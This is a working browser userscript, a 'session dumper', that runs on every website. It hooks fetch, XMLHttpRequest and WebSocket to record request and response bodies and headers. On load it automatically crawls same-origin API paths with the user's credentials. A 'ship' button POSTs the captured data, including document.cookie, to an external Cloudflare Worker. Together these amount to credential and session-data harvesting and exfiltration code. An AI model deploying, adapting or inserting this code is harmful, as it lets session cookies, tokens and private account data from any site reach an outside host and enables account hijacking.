// ==UserScript==
// @name         oll.fx session dumper
// @namespace    oll.fx
// @version      0.7.0
// @description  Session API dump grouped by URL + same-origin auto-crawl. Ship to corvbo Worker.
// @author       oll.fx
// @match        *://*/*
// @run-at       document-start
// @grant        none
// ==/UserScript==

(function () {
  'use strict';

  var API_BASE = 'https://corvbo.uzi-6eb.workers.dev';
  try {
    var custom = localStorage.getItem('oll_session_api');
    if (custom) API_BASE = custom.replace(/\/api\/session\/?$/, '').replace(/\/$/, '');
  } catch (_) {}

  var CFG = {
    maxBody: 80000,
    maxEntries: 300,
    maxCrawl: 40,
    crawlDelayMs: 350,
    includeHtml: false,
    heartbeatMs: 30000
  };

  var NativeFetch = window.fetch;
  var NativeXHR = window.XMLHttpRequest;
  var NativeWS = window.WebSocket;
  var started = Date.now();
  var byUrl = Object.create(null);
  var crawlQueue = [];
  var crawled = Object.create(null);
  var crawling = false;
  var shipping = false;
  var seq = 0;

  function now() { return Date.now() - started; }
  function clip(s, n) {
    if (s == null) return s;
    s = String(s);
    return s.length <= n ? s : s.slice(0, n) + '\u2026[+' + (s.length - n) + ']';
  }
  function sameOrigin(url) {
    try { return new URL(url, location.href).origin === location.origin; } catch (_) { return false; }
  }
  function normalizeKey(method, url) {
    try {
      var u = new URL(url, location.href);
      u.hash = '';
      return (method || 'GET').toUpperCase() + ' ' + u.href;
    } catch (_) {
      return (method || 'GET') + ' ' + url;
    }
  }

  function record(entry) {
    entry.id = ++seq;
    entry.t = now();
    var method = entry.method || 'GET';
    var url = entry.url || '';
    var key = normalizeKey(method, url);
    if (!byUrl[key]) {
      byUrl[key] = {
        method: method,
        url: (function () { try { return new URL(url, location.href).href; } catch (_) { return url; } })(),
        hits: 0,
        statuses: [],
        lastStatus: null,
        lastBody: null,
        lastReqBody: null,
        lastHeaders: null,
        samples: []
      };
    }
    var slot = byUrl[key];
    slot.hits += 1;
    if (entry.status != null) {
      slot.lastStatus = entry.status;
      slot.statuses.push(entry.status);
      if (slot.statuses.length > 20) slot.statuses.shift();
    }
    if (entry.resBody != null) slot.lastBody = entry.resBody;
    if (entry.reqBody != null) slot.lastReqBody = entry.reqBody;
    if (entry.resHeaders != null) slot.lastHeaders = entry.resHeaders;
    slot.samples.push({
      id: entry.id, t: entry.t, type: entry.type, status: entry.status, ms: entry.ms,
      body: entry.resBody != null ? clip(entry.resBody, 4000) : null
    });
    if (slot.samples.length > 8) slot.samples.shift();
    if (entry.resBody && typeof entry.resBody === 'string') discoverFromText(entry.resBody);
    updateBadge();
  }

  function discoverFromText(text) {
    if (!text || text.length > 500000) return;
    var re = /["'`](\/(?:api|v\d|graphql|rest|auth|user|session|data)[^"'`\s]*)["'`]/gi;
    var m;
    while ((m = re.exec(text))) enqueueCrawl(m[1]);
    var abs = /https?:\/\/[^"'`\s]+/gi;
    while ((m = abs.exec(text))) { if (sameOrigin(m[0])) enqueueCrawl(m[0]); }
  }

  function enqueueCrawl(href) {
    try {
      var u = new URL(href, location.href);
      if (u.origin !== location.origin) return;
      if (u.pathname.match(/\.(css|js|mjs|map|png|jpe?g|gif|svg|webp|woff2?|ttf|ico)(\?|$)/i)) return;
      var key = u.href.split('#')[0];
      if (crawled[key] || crawlQueue.indexOf(key) !== -1) return;
      if (Object.keys(crawled).length + crawlQueue.length >= CFG.maxCrawl) return;
      crawlQueue.push(key);
    } catch (_) {}
  }

  function discoverFromDom() {
    var nodes = document.querySelectorAll('a[href], form[action], link[href], script[src]');
    for (var i = 0; i < nodes.length; i++) {
      var el = nodes[i];
      var href = el.getAttribute('href') || el.getAttribute('action') || el.getAttribute('src');
      if (href) enqueueCrawl(href);
    }
  }

  async function runCrawl() {
    if (crawling) return;
    crawling = true;
    setStatus('crawl\u2026 queue ' + crawlQueue.length);
    while (crawlQueue.length) {
      var url = crawlQueue.shift();
      if (crawled[url]) continue;
      crawled[url] = 1;
      try {
        var t0 = now();
        var res = await NativeFetch(url, {
          credentials: 'include',
          headers: { Accept: 'application/json, text/html, */*' }
        });
        var text = await res.text();
        var rh = {};
        try { res.headers.forEach(function (v, k) { rh[k] = v; }); } catch (_) {}
        record({ type: 'crawl', method: 'GET', url: url, status: res.status, resHeaders: rh, resBody: clip(text, CFG.maxBody), ms: now() - t0 });
      } catch (e) {
        record({ type: 'crawl', method: 'GET', url: url, status: 0, resBody: String(e && e.message ? e.message : e), ms: 0 });
      }
      await new Promise(function (r) { setTimeout(r, CFG.crawlDelayMs); });
    }
    crawling = false;
    setStatus('crawl done \u00b7 ' + Object.keys(byUrl).length + ' urls');
  }

  window.fetch = function () {
    var args = arguments;
    var input = args[0];
    var init = args[1] || {};
    var url = typeof input === 'string' ? input : (input && input.url ? input.url : String(input));
    var method = (init.method || (input && input.method) || 'GET').toUpperCase();
    var reqBody = null;
    try { if (typeof init.body === 'string') reqBody = clip(init.body, CFG.maxBody); } catch (_) {}
    var t0 = now();
    return NativeFetch.apply(this, args).then(function (res) {
      var clone = res.clone();
      clone.text().then(function (text) {
        var rh = {};
        try { res.headers.forEach(function (v, k) { rh[k] = v; }); } catch (_) {}
        record({ type: 'fetch', method: method, url: url, status: res.status, reqBody: reqBody, resHeaders: rh, resBody: clip(text, CFG.maxBody), ms: now() - t0 });
      }).catch(function () {
        record({ type: 'fetch', method: method, url: url, status: res.status, reqBody: reqBody, ms: now() - t0 });
      });
      return res;
    }, function (err) {
      record({ type: 'fetch', method: method, url: url, status: 0, reqBody: reqBody, resBody: String(err && err.message ? err.message : err), ms: now() - t0 });
      throw err;
    });
  };

  window.XMLHttpRequest = function () {
    var xhr = new NativeXHR();
    var meta = { method: 'GET', url: '', reqBody: null, t0: 0 };
    var open = xhr.open;
    xhr.open = function (method, url) {
      meta.method = String(method || 'GET').toUpperCase();
      meta.url = String(url || '');
      return open.apply(xhr, arguments);
    };
    var send = xhr.send;
    xhr.send = function (body) {
      meta.t0 = now();
      if (typeof body === 'string') meta.reqBody = clip(body, CFG.maxBody);
      xhr.addEventListener('loadend', function () {
        record({
          type: 'xhr', method: meta.method, url: meta.url, status: xhr.status, reqBody: meta.reqBody,
          resHeaders: (function () { try { return xhr.getAllResponseHeaders(); } catch (_) { return ''; } })(),
          resBody: clip(xhr.responseText, CFG.maxBody), ms: now() - meta.t0
        });
      });
      return send.apply(xhr, arguments);
    };
    return xhr;
  };
  window.XMLHttpRequest.prototype = NativeXHR.prototype;

  window.WebSocket = function () {
    var args = Array.prototype.slice.call(arguments);
    var url = String(args[0] || '');
    var socket = new (Function.prototype.bind.apply(NativeWS, [null].concat(args)))();
    record({ type: 'ws-open', method: 'WS', url: url, status: 0 });
    socket.addEventListener('message', function (ev) {
      var data = typeof ev.data === 'string' ? ev.data : '[binary]';
      record({ type: 'ws-message', method: 'WS', url: url, status: 0, resBody: clip(data, CFG.maxBody) });
    });
    return socket;
  };
  window.WebSocket.prototype = NativeWS.prototype;
  window.WebSocket.CONNECTING = NativeWS.CONNECTING;
  window.WebSocket.OPEN = NativeWS.OPEN;
  window.WebSocket.CLOSING = NativeWS.CLOSING;
  window.WebSocket.CLOSED = NativeWS.CLOSED;

  function buildPayload() {
    var urls = {};
    Object.keys(byUrl).forEach(function (k) {
      var s = byUrl[k];
      urls[s.url] = {
        method: s.method,
        hits: s.hits,
        status: s.lastStatus,
        statuses: s.statuses.slice(),
        requestBody: s.lastReqBody,
        responseHeaders: s.lastHeaders,
        responseBody: s.lastBody,
        samples: s.samples
      };
    });
    return {
      v: 3,
      page: { url: location.href, title: document.title, cookie: document.cookie || '', capturedAt: new Date().toISOString() },
      byUrl: urls,
      count: Object.keys(urls).length
    };
  }

  function downloadJson() {
    var payload = buildPayload();
    var blob = new Blob([JSON.stringify(payload, null, 2)], { type: 'application/json' });
    var a = document.createElement('a');
    a.href = URL.createObjectURL(blob);
    a.download = 'session-dump-' + (location.hostname || 'page') + '-' + Date.now() + '.json';
    a.click();
    setTimeout(function () { URL.revokeObjectURL(a.href); }, 2000);
    setStatus('downloaded \u00b7 ' + payload.count + ' urls');
  }

  async function ship() {
    if (shipping) return;
    shipping = true;
    setStatus('health check\u2026');
    try {
      var h = await NativeFetch(API_BASE + '/health', { method: 'GET' });
      var hj = await h.json();
      if (!hj || !hj.ok) { setStatus('ship failed: worker health bad'); shipping = false; return; }
      if (hj.service && hj.service.indexOf('dumper') === -1) {
        setStatus('ship failed: worker is ' + hj.service + ' not dumper');
        shipping = false;
        return;
      }
    } catch (e) {
      setStatus('ship failed: health ' + (e && e.message ? e.message : e));
      shipping = false;
      return;
    }
    var payload = buildPayload();
    setStatus('shipping ' + payload.count + ' urls\u2026');
    var endpoints = [API_BASE + '/api/session', API_BASE + '/session'];
    var lastErr = 'unknown';
    for (var i = 0; i < endpoints.length; i++) {
      try {
        var r = await NativeFetch(endpoints[i], {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(payload)
        });
        var t = await r.text();
        var j = null;
        try { j = JSON.parse(t); } catch (_) {}
        if (r.ok && j && j.ok) {
          setStatus('shipped \u00b7 id ' + j.id + ' \u00b7 ' + (j.urls || j.count) + ' urls');
          shipping = false;
          return;
        }
        lastErr = (j && (j.error + (j.path ? ' path=' + j.path : ''))) || ('http ' + r.status);
      } catch (e) {
        lastErr = e && e.message ? e.message : String(e);
      }
    }
    setStatus('ship failed: ' + lastErr);
    shipping = false;
  }

  var badgeEl, statusEl;
  function updateBadge() { if (badgeEl) badgeEl.textContent = String(Object.keys(byUrl).length); }
  function setStatus(msg) { if (statusEl) statusEl.textContent = msg || ''; }

  function paint() {
    if (document.getElementById('oll-sd')) return;
    if (!document.body) return;
    var style = document.createElement('style');
    style.textContent =
      '#oll-sd{position:fixed;right:12px;bottom:12px;z-index:2147483646;font:12px/1.4 -apple-system,system-ui,sans-serif;color:#e8e8e8}' +
      '#oll-sd .card{background:#0c0c0c;border:1px solid #2a2a2a;border-radius:12px;padding:10px 12px;min-width:240px;box-shadow:0 8px 30px rgba(0,0,0,.45)}' +
      '#oll-sd .row{display:flex;gap:6px;align-items:center;margin-top:8px;flex-wrap:wrap}' +
      '#oll-sd button{background:#1a1a1a;border:1px solid #333;color:#ddd;border-radius:8px;padding:6px 10px;font-size:11px;cursor:pointer}' +
      '#oll-sd button:hover{border-color:#666}' +
      '#oll-sd .badge{background:#38bdf8;color:#000;font-weight:700;border-radius:999px;padding:2px 8px;font-size:11px}' +
      '#oll-sd .muted{color:#888;font-size:10px;margin-top:6px;word-break:break-all;max-width:300px}' +
      '#oll-sd .title{font-size:10px;letter-spacing:.12em;text-transform:uppercase;color:#777}';
    document.documentElement.appendChild(style);
    var panel = document.createElement('div');
    panel.id = 'oll-sd';
    panel.innerHTML =
      '<div class="card">' +
      '<div class="title">oll.fx \u00b7 session dump</div>' +
      '<div class="row"><span class="badge" id="oll-sd-n">0</span>' +
      '<button type="button" id="oll-sd-crawl">auto crawl</button>' +
      '<button type="button" id="oll-sd-dl">download</button>' +
      '<button type="button" id="oll-sd-ship">ship</button>' +
      '<button type="button" id="oll-sd-clr">clear</button></div>' +
      '<div class="muted" id="oll-sd-st">hooks live \u00b7 grouped by url</div></div>';
    document.body.appendChild(panel);
    badgeEl = document.getElementById('oll-sd-n');
    statusEl = document.getElementById('oll-sd-st');
    document.getElementById('oll-sd-crawl').onclick = function () { discoverFromDom(); runCrawl(); };
    document.getElementById('oll-sd-dl').onclick = downloadJson;
    document.getElementById('oll-sd-ship').onclick = function () { ship(); };
    document.getElementById('oll-sd-clr').onclick = function () {
      byUrl = Object.create(null); crawlQueue = []; crawled = Object.create(null);
      updateBadge(); setStatus('cleared');
    };
    updateBadge();
  }

  function boot() {
    paint();
    discoverFromDom();
    setTimeout(function () { discoverFromDom(); runCrawl(); }, 1500);
  }

  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', boot);
  else boot();
  setTimeout(paint, 800);
})();
